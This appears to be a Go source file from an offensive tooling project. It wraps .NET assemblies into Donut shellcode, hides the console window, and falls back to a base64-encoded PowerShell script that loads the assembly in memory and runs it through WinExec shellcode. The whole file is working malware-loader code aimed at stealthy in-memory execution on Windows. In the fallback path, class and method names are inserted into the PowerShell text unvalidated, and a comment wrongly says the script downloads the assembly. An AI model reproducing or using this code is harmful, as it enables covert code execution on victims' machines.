package payload

import (
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"log/slog"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"

	"github.com/r0si/sovereign/pkg/winproc"
)

// DonutConfig holds parameters for Donut shellcode generation.
type DonutConfig struct {
	Assembly   []byte // .NET assembly binary
	ClassName  string // optional: assembly class to instantiate
	MethodName string // optional: method to call (default: Main)
	Args       string // optional: command-line arguments
	Arch       string // "x86", "amd64", or "" (default amd64)
	Entropy    int    // 1-3, default 3 (max)
}

// GenerateDonutShellcode calls the donut CLI to convert a .NET assembly
// into position-independent shellcode. Falls back to PowerShell-based
// shellcode if donut is not available.
func GenerateDonutShellcode(ctx context.Context, cfg DonutConfig) ([]byte, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	// First try: use donut CLI
	donutPath := findDonutCLI()
	if donutPath != "" {
		return generateWithDonutCLI(ctx, donutPath, cfg)
	}
	// Fallback: PowerShell download + execute shellcode. This behaves very
	// differently (network download indicator, no PE entropy), so it is
	// logged explicitly instead of silently substituting.
	slog.Warn("donut CLI not found; falling back to PowerShell-based shellcode",
		"hint", "install donut (https://github.com/TheWover/donut) and place it in PATH, tools/, or bin/")
	return generateFallbackShellcode(cfg)
}

func findDonutCLI() string {
	candidates := []string{"donut", "donut.exe", "donut_x86.exe"}
	for _, name := range candidates {
		if p, err := exec.LookPath(name); err == nil {
			return p
		}
	}
	// Also check common locations
	exe, err := os.Executable()
	if err != nil {
		return ""
	}
	baseDir := filepath.Dir(exe)
	dirs := []string{filepath.Join(baseDir, "tools"), filepath.Join(baseDir, "bin"), filepath.Join(baseDir, "internal", "payload", "tools")}
	for _, dir := range dirs {
		for _, name := range candidates {
			p := filepath.Join(dir, name)
			if _, err := os.Stat(p); err == nil {
				return p
			}
		}
	}
	return ""
}

var safeArgPattern = regexp.MustCompile(`^[a-zA-Z0-9._\-\[\], ]*$`)

func validateDonutArgs(cfg DonutConfig) error {
	if cfg.ClassName != "" && !safeArgPattern.MatchString(cfg.ClassName) {
		return fmt.Errorf("invalid ClassName: contains disallowed characters")
	}
	if cfg.MethodName != "" && !safeArgPattern.MatchString(cfg.MethodName) {
		return fmt.Errorf("invalid MethodName: contains disallowed characters")
	}
	if cfg.Args != "" && !safeArgPattern.MatchString(cfg.Args) {
		return fmt.Errorf("invalid Args: contains disallowed characters")
	}
	switch cfg.Arch {
	case "", "x86", "amd64":
	default:
		return fmt.Errorf("invalid Arch: must be x86, amd64, or empty")
	}
	if cfg.Entropy != 0 && (cfg.Entropy < 1 || cfg.Entropy > 3) {
		return fmt.Errorf("invalid Entropy: must be 1-3")
	}
	return nil
}

func generateWithDonutCLI(ctx context.Context, donutPath string, cfg DonutConfig) ([]byte, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	if err := validateDonutArgs(cfg); err != nil {
		return nil, err
	}

	tmpDir, err := os.MkdirTemp("", "donut_*")
	if err != nil {
		return nil, fmt.Errorf("temp dir: %w", err)
	}
	defer os.RemoveAll(tmpDir)

	asmPath := filepath.Join(tmpDir, "assembly.dll")
	// 0600: the tmp assembly the donut pipeline executes/reads is uploaded
	// task material; only the build user needs it.
	if err := os.WriteFile(asmPath, cfg.Assembly, 0600); err != nil {
		return nil, fmt.Errorf("write assembly: %w", err)
	}

	arch := cfg.Arch
	if arch == "" {
		arch = "amd64"
	}

	args := []string{
		"-i", asmPath,
		"-a", arch,
		"-b", "2",
	}
	if cfg.ClassName != "" {
		args = append(args, "-c", cfg.ClassName)
	}
	if cfg.MethodName != "" {
		args = append(args, "-m", cfg.MethodName)
	}
	if cfg.Args != "" {
		args = append(args, "-p", cfg.Args)
	}
	if cfg.Entropy > 0 {
		args = append(args, "-e", fmt.Sprintf("%d", cfg.Entropy))
	} else {
		args = append(args, "-e", "3")
	}

	outPath := filepath.Join(tmpDir, "loader.bin")
	args = append(args, "-o", outPath)

	ctx, cancel := context.WithTimeout(ctx, buildTimeout)
	defer cancel()
	cmd := exec.CommandContext(ctx, donutPath, args...)
	winproc.HideConsole(cmd)
	var stderr bytes.Buffer
	cmd.Stderr = &stderr
	if err := cmd.Run(); err != nil {
		if ctx.Err() == context.DeadlineExceeded {
			return nil, fmt.Errorf("donut CLI timed out after %s: %w (%v)", buildTimeout, ctx.Err(), err)
		}
		if err := ctx.Err(); err != nil {
			return nil, fmt.Errorf("donut CLI canceled: %w", err)
		}
		return nil, fmt.Errorf("donut CLI failed: %w\n%s", err, stderr.String())
	}
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	data, err := os.ReadFile(outPath)
	if err != nil {
		return nil, fmt.Errorf("read donut output: %w", err)
	}
	return data, nil
}

// generateFallbackShellcode creates a minimal PowerShell-based shellcode
// that downloads the assembly and executes it in memory.
func generateFallbackShellcode(cfg DonutConfig) ([]byte, error) {
	b64 := base64.StdEncoding.EncodeToString(cfg.Assembly)

	psCmd := fmt.Sprintf(`
$bytes=[System.Convert]::FromBase64String('%s');
$asm=[System.Reflection.Assembly]::Load($bytes);
$ep=$asm.EntryPoint;
if ($ep) {
    $ep.Invoke($null, @(,[string[]]@()))
} elseif ('%s' -ne '' -and '%s' -ne '') {
    $t=$asm.GetType('%s');
    $m=$t.GetMethod('%s', [System.Reflection.BindingFlags]'Static,Public,NonPublic');
    if ($m) { $m.Invoke($null, @(,[string[]]@())) } else { throw 'configured method not found' }
} else {
    throw 'assembly has no EntryPoint and no class/method configured'
}
`, b64, cfg.ClassName, cfg.MethodName, cfg.ClassName, cfg.MethodName)

	// Encode as base64 PowerShell command for -EncodedCommand
	encoded := base64.StdEncoding.EncodeToString([]byte(psCmd))

	// Generate x64 shellcode that runs: powershell -EncodedCommand <b64>
	// This is a minimal WinExec shellcode pattern
	sc := buildPowershellWinExecShellcode(encoded)
	return sc, nil
}
